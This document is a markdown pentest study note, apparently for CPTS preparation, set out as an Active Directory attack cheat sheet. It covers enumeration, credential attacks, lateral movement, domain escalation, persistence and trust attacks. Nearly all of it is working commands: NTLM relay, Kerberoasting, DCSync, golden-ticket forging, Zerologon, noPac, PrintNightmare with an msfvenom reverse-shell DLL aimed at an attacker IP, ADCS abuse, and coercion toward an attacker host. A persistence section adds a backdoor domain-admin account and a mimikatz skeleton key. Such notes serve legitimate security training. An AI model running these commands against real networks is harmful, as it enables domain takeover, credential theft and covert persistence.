---
tags:
  - cpts
  - active-directory
  - bloodhound
  - kerberoasting
  - lateral-movement
  - persistence
date: "2026-08-16"
status: complete
difficulty: advanced
---

# 🏰 Active Directory Attacks

> [!ABSTRACT] Goal
> Enumerate the AD environment, identify misconfigurations and privilege escalation paths, and compromise the domain.

> [!CAUTION] The Golden Rule
> **⚠️ Map the full AD environment with BloodHound BEFORE launching attacks.** Blind attacks waste time and trigger alerts.

---

## 🕵️‍♂️ 6.1 AD Enumeration

### Initial Domain Enumeration
> [!EXAMPLE] Native Windows Commands
> ```powershell
> # Get domain info (requires domain user)
> net user /domain                    # List domain users
> net group /domain                   # List domain groups
> net group "Domain Admins" /domain   # List domain admins
> net accounts /domain                # Password policy
> systeminfo | findstr /i "domain"
> ```

> [!EXAMPLE] PowerView Enumeration
> ```powershell
> # Import: Import-Module .\PowerView.ps1  OR  . .\PowerView.ps1
> 
> Get-Domain                          # Domain info
> Get-DomainController                # List DCs
> Get-DomainUser                      # All users
> Get-DomainUser -SPN                 # Kerberoastable users (have SPNs)
> Get-DomainUser -PreauthNotRequired  # AS-REP Roastable users
> Get-DomainGroup -Identity "Domain Admins" | Select-Object member
> Get-DomainComputer                  # All computers
> Get-DomainGPO                       # Group Policy Objects
> Find-LocalAdminAccess               # Where am I local admin? (noisy)
> Get-DomainTrust                     # Domain trusts
> Invoke-ShareFinder                  # Find accessible shares
> Find-InterestingDomainAcl -ResolveGUIDs  # Find misconfigured ACLs
> ```

### BloodHound Data Collection
> [!EXAMPLE] SharpHound (Windows)
> ```powershell
> # SharpHound – collect all AD data
> .\SharpHound.exe -c All --outputdirectory C:\Temp\
> .\SharpHound.exe -c All,GPOLocalGroup --outputdirectory C:\Temp\   # Include GPO data
> .\SharpHound.exe -c All --stealth --outputdirectory C:\Temp\      # Quieter collection
> Invoke-BloodHound -CollectionMethod All -OutputDirectory C:\Temp\
> ```

> [!EXAMPLE] BloodHound Collection (Linux)
> ```bash
> # With credentials
> bloodhound-python -u <user> -p <pass> -d <domain> -ns <DC-IP> -c all
> bloodhound-python -u <user> -p <pass> -d <domain> -ns <DC-IP> -c all --zip
> 
> # netexec BloodHound collection
> netexec ldap <DC-IP> -u <user> -p <pass> --bloodhound -ns <DC-IP> -c all
> 
> # Import into BloodHound
> # Start neo4j: sudo neo4j start
> bloodhound
> # Drag and drop the .zip file into BloodHound
> ```

> [!CHECK] Key BloodHound Queries
> - "Find Shortest Paths to Domain Admins"
> - "Find AS-REP Roastable Users"
> - "Find Kerberoastable Users"
> - "Find Principals with DCSync Rights"
> - "Users with Most Local Admin Rights"
> - "Shortest Paths to Unconstrained Delegation Systems"
> - "Find Computers where Domain Users are Local Admin"
> - "Shortest Path from Owned Principals to High Value Targets"
> - "Find All Paths from Domain Users to High Value Targets"

### LDAP Enumeration (from Linux)
> [!EXAMPLE] ldapsearch & windapsearch
> ```bash
> # With credentials
> ldapsearch -x -H ldap://<DC-IP> -D "<user>@<domain>" -w "<pass>" -b "DC=<domain>,DC=<tld>" "(objectClass=user)" sAMAccountName description
> 
> # Enumerate computers
> ldapsearch -x -H ldap://<DC-IP> -D "<user>@<domain>" -w "<pass>" -b "DC=<domain>,DC=<tld>" "(objectClass=computer)" name
> 
> # windapsearch
> python3 windapsearch.py --dc-ip <DC-IP> -d <domain> -u <user> -p <pass> --users
> python3 windapsearch.py --dc-ip <DC-IP> -d <domain> -u <user> -p <pass> --da
> python3 windapsearch.py --dc-ip <DC-IP> -d <domain> -u <user> -p <pass> --computers
> ```

---

## 🔑 6.2 Credential Attacks

### LLMNR/NBT-NS Poisoning (Responder)
> [!INFO] Concept
> Intercepts authentication broadcasts on the network → captures NTLMv2 hashes. Best run at start of engagement, especially during business hours.

> [!EXAMPLE] Responder & Cracking
> ```bash
> sudo responder -I eth0 -dwFv
> 
> # Crack captured hashes
> hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt --force
> john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
> ```

> [!EXAMPLE] NTLM Relay Attack
> *Requires: SMB signing disabled on target.*
> ```bash
> # Step 1: Identify targets without SMB signing
> netexec smb 192.168.1.0/24 --gen-relay-list relay_targets.txt
> 
> # Step 2: Start Responder (disable SMB/HTTP to avoid capturing instead of relaying)
> sudo responder -I eth0 -dwFv --disable-ess
> # Edit /etc/responder/Responder.conf: SMB = Off, HTTP = Off
> 
> # Step 3: Start ntlmrelayx
> # Relay to get command execution:
> ntlmrelayx.py -tf relay_targets.txt -smb2support -c "whoami"
> # Relay to dump SAM:
> ntlmrelayx.py -tf relay_targets.txt -smb2support
> # Relay to add a user to domain admins (via LDAP):
> ntlmrelayx.py -t ldaps://<DC-IP> --escalate-user <user>
> # Relay to get a Meterpreter session:
> ntlmrelayx.py -tf relay_targets.txt -smb2support -e shell.exe
> 
> # mitm6 + ntlmrelayx (IPv6 DNS poisoning → WPAD → relay)
> sudo mitm6 -d <domain>
> ntlmrelayx.py -6 -t ldaps://<DC-IP> -wh attacker-wpad.<domain> --delegate-access
> ```

### Password Spraying
> [!CAUTION] Warning
> **NEVER spray without knowing the lockout policy first!**
> Check via `net accounts /domain` OR `Get-DomainPolicy`.

> [!EXAMPLE] Spraying Tools
> ```bash
> # CrackMapExec (netexec) password spray
> netexec smb <DC-IP> -u users.txt -p 'Password123' --continue-on-success
> netexec smb <DC-IP> -u users.txt -p 'Summer2024!' --continue-on-success
> 
> # Kerbrute password spray (more stealthy – no failed event 4625)
> kerbrute passwordspray --dc <DC-IP> -d <domain> users.txt 'Password123'
> ```
> *Build user list from OSINT / enum. Common patterns: `firstname.lastname`, `flastname`, `firstnamel`.*

### AS-REP Roasting
> [!INFO] Concept
> Users without Kerberos pre-authentication required → can get encrypted hash without credentials.

> [!EXAMPLE] AS-REP Roasting & Cracking
> ```bash
> # From Linux (no creds needed if users are known)
> GetNPUsers.py <domain>/ -usersfile users.txt -dc-ip <DC-IP> -outputfile asrep_hashes.txt -no-pass
> 
> # From Linux (with creds – auto-finds vulnerable accounts)
> GetNPUsers.py <domain>/<user>:<pass> -dc-ip <DC-IP> -outputfile asrep_hashes.txt
> 
> # Crack hash (mode 18200)
> hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt --force
> ```
> ```powershell
> # From Windows (PowerView)
> Get-DomainUser -PreauthNotRequired | select samaccountname
> ```

### Kerberoasting
> [!INFO] Concept
> Request TGS for accounts with SPNs → offline crack the service ticket hash.

> [!EXAMPLE] Kerberoasting & Cracking
> ```bash
> # From Linux
> GetUserSPNs.py <domain>/<user>:<pass> -dc-ip <DC-IP> -outputfile kerberoast_hashes.txt
> 
> # Crack hash (mode 13100)
> hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt --force
> ```
> ```powershell
> # From Windows (PowerView)
> Get-DomainUser -SPN | select samaccountname, serviceprincipalname
> Invoke-Kerberoast -OutputFormat Hashcat | Select-Object -ExpandProperty hash
> ```

---

## 🏃 6.3 Lateral Movement

### Pass the Hash (PtH)
> [!EXAMPLE] PtH Execution
> ```bash
> # Use NTLM hash to authenticate without cracking
> netexec smb <target-IP> -u <user> -H <NTLM-hash>
> netexec smb 192.168.1.0/24 -u Administrator -H <hash> --local-auth
> 
> # WMI execution
> impacket-wmiexec <domain>/<user>@<IP> -hashes :<NTLM-hash>
> 
> # PSExec
> impacket-psexec <domain>/<user>@<IP> -hashes :<NTLM-hash>
> 
> # Evil-WinRM
> evil-winrm -i <IP> -u <user> -H <NTLM-hash>
> ```

### Pass the Ticket (PtT) & Overpass the Hash
> [!EXAMPLE] Kerberos Ticket Abuse
> ```powershell
> # Pass the Ticket: Dump tickets from memory
> # mimikatz# sekurlsa::tickets /export
> ```
> ```bash
> # Import ticket on Linux:
> export KRB5CCNAME=/path/to/ticket.ccache
> klist    # Verify ticket
> 
> # Use ticket with impacket tools:
> secretsdump.py -k -no-pass <domain>/<user>@<DC-hostname>
> ```
> ```powershell
> # Overpass the Hash: Convert NTLM hash into a Kerberos TGT
> # mimikatz# sekurlsa::pth /user:<user> /domain:<domain> /ntlm:<hash> /run:powershell.exe
> # Now use PowerShell with domain auth using the hash
> ```

### Remote Execution Methods
> [!EXAMPLE] Impacket & NetExec Remote Execution
> ```bash
> # PsExec (creates service – noisy, logged)
> impacket-psexec <domain>/<user>:<pass>@<IP>
> 
> # WMI (less noisy than PsExec)
> impacket-wmiexec <domain>/<user>:<pass>@<IP>
> 
> # DCOM
> impacket-dcomexec <domain>/<user>:<pass>@<IP>
> 
> # SMBexec (file-less – no binary on disk)
> impacket-smbexec <domain>/<user>:<pass>@<IP>
> 
> # WinRM
> evil-winrm -i <IP> -u <user> -p <pass>
> 
> # netexec – run commands across multiple hosts
> netexec smb 192.168.1.0/24 -u <user> -p <pass> -x "whoami"
> netexec winrm <IP> -u <user> -p <pass> -x "whoami"
> netexec mssql <IP> -u <user> -p <pass> -q "SELECT @@version"
> 
> # Spray credentials across domain
> netexec smb <DC-IP> -u users.txt -p 'Password123!' --continue-on-success
> netexec smb <DC-IP> -u users.txt -H hashes.txt --continue-on-success    # Pass the hash spray
> ```

---

## 📈 6.4 Domain Privilege Escalation

### ACL / ACE Abuse
> [!INFO] Common Abusable ACLs
> - **GenericAll:** Full control over object (reset password, add to group, etc.)
> - **GenericWrite:** Write properties (set SPN for Kerberoasting, write script path)
> - **WriteOwner:** Take ownership of object
> - **WriteDACL:** Modify DACL (grant yourself permissions)
> - **ForceChangePassword:** Reset user's password without knowing current password
> - **AllExtendedRights:** Includes ability to reset passwords + more

> [!EXAMPLE] Abusing ACLs with PowerView
> ```powershell
> # Find misconfigured ACLs
> Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match "<your-user>"}
> 
> # Abuse GenericAll on user (reset password):
> $pass = ConvertTo-SecureString "NewPass123!" -AsPlainText -Force
> Set-DomainUserPassword -Identity <target-user> -AccountPassword $pass
> 
> # Abuse GenericAll on group (add self to group):
> Add-DomainGroupMember -Identity "Domain Admins" -Members <your-user>
> ```

### DCSync Attack
> [!INFO] Concept
> Requires: `DS-Replication-Get-Changes` + `DS-Replication-Get-Changes-All` rights (Domain Admin, Enterprise Admin, or explicitly delegated). Simulates DC replication to dump all hashes.

> [!EXAMPLE] DCSync Execution
> ```bash
> # Dump all hashes from DC
> secretsdump.py <domain>/<user>:<pass>@<DC-IP>
> secretsdump.py -hashes :<NTLM-hash> <domain>/<user>@<DC-IP>
> ```
> ```powershell
> # With mimikatz (from DC or privileged context)
> # mimikatz# lsadump::dcsync /domain:<domain> /user:krbtgt
> # mimikatz# lsadump::dcsync /domain:<domain> /all /csv
> ```

### Golden & Silver Ticket Attacks
> [!EXAMPLE] Golden Ticket (Domain-wide persistence)
> *Requires: `krbtgt` hash (from DCSync or LSASS dump). Creates a forged TGT valid for 10 years for ANY user.*
> ```powershell
> # Get domain SID
> Get-DomainSID          # PowerView
> # impacket-getPac -targetUser administrator <domain>/<user>:<pass>
> 
> # Create golden ticket (mimikatz)
> # mimikatz# kerberos::golden /user:Administrator /domain:<domain> /sid:<SID> /krbtgt:<krbtgt-hash> /ptt
> ```
> ```bash
> # Create golden ticket (ticketer.py – Linux)
> ticketer.py -nthash <krbtgt-hash> -domain-sid <SID> -domain <domain> Administrator
> export KRB5CCNAME=Administrator.ccache
> secretsdump.py -k -no-pass <domain>/Administrator@<DC-hostname>
> ```

> [!EXAMPLE] Silver Ticket (Service-specific persistence)
> *Requires: service account hash. Grants access to that specific service only. More stealthy than golden ticket (no contact with DC needed).*
> ```bash
> ticketer.py -nthash <service-account-hash> -domain-sid <SID> -domain <domain> -spn <service>/<hostname> Administrator
> ```

### Constrained/Unconstrained Delegation Abuse
> [!EXAMPLE] Delegation Enumeration & Abuse
> ```powershell
> # Unconstrained Delegation – machine stores TGTs of connecting users
> # Find machines with unconstrained delegation:
> Get-DomainComputer -Unconstrained | select name
> # If you can compromise that machine → capture TGTs from printer bug / coerce:
> # SpoolSample / Petitpotam → force DC to authenticate → capture TGT
> 
> # Constrained Delegation – can impersonate users to specific services
> Get-DomainComputer -TrustedToAuth | select name, msds-allowedtodelegateto
> Get-DomainUser -TrustedToAuth
> ```
> ```bash
> # Abuse Constrained Delegation: getST.py
> getST.py -spn cifs/<target-host> -impersonate Administrator <domain>/<user>:<pass>
> export KRB5CCNAME=Administrator.ccache
> psexec.py -k -no-pass <domain>/Administrator@<target-host>
> ```

---

## 🏗️ 6.5 Domain Persistence

> [!CHECK] Persistence Mechanisms
> - **Golden Ticket:** Persists until `krbtgt` password changed twice (See 6.4).
> - **Create new domain admin account:**
>   ```powershell
>   net user backdoor Password123! /add /domain
>   net group "Domain Admins" backdoor /add /domain
>   ```
> - **Add SSH key:** (if Linux hosts in domain) `echo '<your-pubkey>' >> /root/.ssh/authorized_keys`
> - **Skeleton Key:** (mimikatz – patches LSASS, allows master password)
>   ```powershell
>   # mimikatz# misc::skeleton    # All users can now login with password: mimikatz
>   ```
> - **AdminSDHolder Abuse:** Persistent ACL modification. Modify AdminSDHolder container permissions → propagates to protected groups hourly. Survives group membership changes.

---

## 💥 6.6 Modern AD Exploits

### PrintNightmare (CVE-2021-1675 / CVE-2021-34527)
> [!EXAMPLE] PrintNightmare Exploitation
> ```bash
> # Check if Print Spooler is running
> netexec smb <IP> -u <user> -p <pass> -M spooler
> 
> # Generate DLL payload
> msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER-IP> LPORT=4444 -f dll -o malicious.dll
> 
> # Setup SMB share on attacker to serve the DLL
> impacket-smbserver share . -smb2support -username user -password pass
> 
> # From Linux
> python3 CVE-2021-1675.py <domain>/<user>:<pass>@<DC-IP> '\\<ATTACKER-IP>\share\malicious.dll'
> ```
> ```bash
> # Metasploit
> # use exploit/windows/dcerpc/cve_2021_1675_printnightmare
> ```

### Zerologon (CVE-2020-1472)
> [!EXAMPLE] Zerologon Exploitation
> *Unauthenticated password reset of DC machine account → instant domain takeover.*
> ```bash
> python3 zerologon_tester.py <DC-NETBIOS-NAME> <DC-IP>          # Check
> python3 cve-2020-1472-exploit.py <DC-NETBIOS-NAME> <DC-IP>     # Exploit
> secretsdump.py -no-pass -just-dc <domain>/<DC-NETBIOS-NAME>$@<DC-IP>  # Dump hashes
> ```
> > [!WARNING] CRITICAL
> > **Restore DC machine account password after exploitation!** Failing to do so will break domain replication and functionality.

### noPac (CVE-2021-42278 + CVE-2021-42287)
> [!EXAMPLE] noPac Exploitation
> *Any domain user → Domain Admin (requires `MachineAccountQuota` ≥ 1).*
> ```bash
> netexec smb <DC-IP> -u <user> -p <pass> -M nopac              # Check
> python3 noPac.py <domain>/<user>:<pass> -dc-ip <DC-IP> --impersonate administrator -dump
> python3 noPac.py <domain>/<user>:<pass> -dc-ip <DC-IP> --impersonate administrator -shell
> ```

### AD Certificate Services (ADCS) – ESC Attacks
> [!EXAMPLE] ADCS Enumeration & ESC1
> ```bash
> # Enumerate
> netexec ldap <DC-IP> -u <user> -p <pass> -M adcs
> certipy find -u <user>@<domain> -p <pass> -dc-ip <DC-IP> -vulnerable
> 
> # ESC1 – Request cert with arbitrary UPN (impersonate Domain Admin)
> certipy req -u <user>@<domain> -p <pass> -dc-ip <DC-IP> \
>   -target <CA-SERVER> -ca <CA-NAME> -template <VULNERABLE-TEMPLATE> \
>   -upn administrator@<domain>
> certipy auth -pfx administrator.pfx -dc-ip <DC-IP>   # Get NTLM hash → PtH
> ```

> [!EXAMPLE] ADCS ESC8 (Relay to CA Web Enrollment)
> ```bash
> ntlmrelayx.py -t http://<CA-SERVER>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
> python3 PetitPotam.py -u <user> -p <pass> <ATTACKER-IP> <DC-IP>  # Coerce DC auth
> certipy auth -pfx dc.pfx -dc-ip <DC-IP>              # DC hash → DCSync
> ```
> ```powershell
> # Certify (Windows)
> .\Certify.exe find /vulnerable
> .\Certify.exe request /ca:<CA-SERVER>\<CA-NAME> /template:<TEMPLATE> /altname:administrator
> ```

### Coercion Attacks
> [!INFO] Concept
> Force DC (or other machines) to authenticate to attacker → capture or relay hash.

> [!EXAMPLE] Coercion Tools
> ```bash
> # PetitPotam (MS-EFSRPC)
> python3 PetitPotam.py <ATTACKER-IP> <DC-IP>
> python3 PetitPotam.py -u <user> -p <pass> -d <domain> <ATTACKER-IP> <DC-IP>
> 
> # PrinterBug
> python3 printerbug.py <domain>/<user>:<pass>@<DC-IP> <ATTACKER-IP>
> 
> # Coercer – automated multi-protocol coercion
> coercer coerce -u <user> -p <pass> -d <domain> -t <DC-IP> -l <ATTACKER-IP>
> ```

---

## 🌐 6.7 Domain Trust Attacks

> [!EXAMPLE] Trust Enumeration
> ```powershell
> Get-DomainTrust
> Get-ADTrust -Filter *
> nltest /domain_trusts
> ```

> [!EXAMPLE] Child Domain → Parent Domain (Enterprise Admin)
> *Requires: `krbtgt` hash of child domain (from DCSync).*
> ```bash
> ticketer.py -nthash <child-krbtgt-hash> \
>   -domain-sid <CHILD-SID> \
>   -domain <child.domain.com> \
>   -extra-sid <PARENT-SID>-519 \
>   administrator
> 
> export KRB5CCNAME=administrator.ccache
> secretsdump.py -k -no-pass <parent.domain.com>/administrator@<PARENT-DC-HOSTNAME>
> ```

> [!EXAMPLE] Cross-Forest Enumeration
> ```powershell
> # If trust exists
> Get-DomainUser -Domain <trustedforest.com>
> Get-DomainComputer -Domain <trustedforest.com>
> ```
> ```bash
> netexec smb <TRUSTED-DC-IP> -u <user>@<domain> -p <pass>
> ```

